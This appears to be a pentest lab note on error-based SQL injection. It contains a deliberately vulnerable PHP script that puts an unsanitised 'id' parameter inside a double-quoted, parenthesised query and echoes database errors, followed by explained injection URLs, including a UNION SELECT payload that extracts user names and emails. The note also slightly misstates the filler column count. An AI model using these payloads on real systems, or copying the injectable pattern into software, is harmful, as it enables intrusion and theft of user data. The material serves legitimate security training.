# error-based-string5.php

```bash
vim error-based-string5.php
```

```php
<?php

// Include the database connection file
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Error Based String - Without quote</title>
</head>
<body>

<div style="margin-top:70px; color:#FFF; font-size:23px; text-align:center;">
  <h1><span class="style4">Error based string</span></h1>
  <font size="3" color="#666666">

  <?php
  // Check if 'id' parameter is set in the GET request
  if (isset($_GET['id'])) {
    // Get the 'id' parameter (unsanitized user input)
    $id = $_GET['id'];

    // Wrap the id inside double quotes, note this is not standard SQL string quoting which uses single quotes.
    $id2 = '"' . $id . '"';

    // Construct the SQL query putting $id2 inside parentheses
    $query = "SELECT * FROM users WHERE id=($id2) LIMIT 0,1";

    // Output the query string for debugging or error-based injection visibility
    // echo $query . "<br>";

    // Execute the query using the database connection
    $result = mysqli_query($connection, $query);

    // If execution fails, output detailed database error message and stop
    if (!$result) {
      die("Database Query Failed: " . print_r(mysqli_error($connection), true));
    }

    // Fetch and display user information from the result set
    while ($row = mysqli_fetch_assoc($result)) {
      echo '<font color="#0000ff">';
      echo 'Your ID: - ' . $row['id'] . "<br>";
      echo 'Your User Name: - ' . $row['name'];
      echo '</font>';
    }
  }
  ?>

  </font>
</div>

</body>
</html>
```

## Important Notes on Vulnerability:

- The input is wrapped in **double quotes** which is non-standard for SQL strings (which typically use single quotes `'`).
- Behavior of double quotes in SQL depends on the database system configuration. It may treat `"string"` as an identifier or string literal.
- Because **no input sanitization or escaping** is done, this script is vulnerable to SQL injection attacks.
- Attacker must craft injection payloads considering the double quotes and parentheses around the input.

> The URLs you provided reveal typical error-based SQL injection payloads designed for a vulnerable script `error-based-string5.php` where the `id` parameter is enclosed in double quotes and parentheses in the SQL query.

## Explanation of the URLs:

1. **Normal request:**
```text
http://192.0.2.31/web-pentest/error-based-string5.php?id=2
```

- Represents a normal request where `id=2`.

- Query likely looks like:

```sql
SELECT * FROM users WHERE id=("2") LIMIT 0,1
```

2. **Commenting out the rest of the query safely:**
```text
http://192.0.2.31/web-pentest/error-based-string5.php?id=2") --+
```

- Payload explanation:
    - The `")` closes the double quotes and the parentheses opened around `$id`.
    - The `--+` SQL comment syntax terminates the rest of the SQL query, with `+` representing a URL-encoded space.
- This safely ends the query to avoid syntax errors, useful to test injection or bypass query restrictions.

> Resulting SQL:

```sql
SELECT * FROM users WHERE id=("2") -- <rest commented out>
```

3. **Union-based data extraction:**
```text
http://192.0.2.31/web-pentest/error-based-string5.php?id=2") union all select group_concat(name),group_concat(email),3,4,5 from users --+
```

- Payload explanation:
    - Closes the double quotes and parentheses with `")`.
    - Uses `union all select` to append a new SELECT statement fetching concatenated user names and emails.
    - The filler values `3,4,5,6,7` match the original column count.
    - The trailing `--+` comments out the rest of the SQL.
- This payload extracts sensitive information from the database using error-based SQL injection.

> Resulting SQL:

```sql
SELECT * FROM users WHERE id=("2")
UNION ALL SELECT group_concat(name), group_concat(email), 3, 4, 5 FROM users -- <rest ignored>
```


## Summary of techniques:

- `")` closes the double quote and parenthesis, important for injecting within a double-quoted and parenthesized parameter.

- `--+` is the comment syntax used to ignore the rest of the query, with URL-encoded space.

- `union all select` extracts data by appending additional select results, requiring careful matching column counts.

- `group_concat()` aggregates multiple rows into a single string for easier retrieval.

> These URLs are practical examples for exploiting error-based SQL injection vulnerabilities in scripts vulnerable to queries like:

```sql
SELECT * FROM users WHERE id=("$id") LIMIT 0,1
```

## Related
- [[Error-based-Basic-Injection]] — concept behind this PoC
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — payloads for this PoC
- [[Different-forms-of-building-SQL-queries]] — vulnerable query patterns
- [[Database-Enumeration]] — enumerate extracted data
- [[Sqlmap]] — automate exploitation
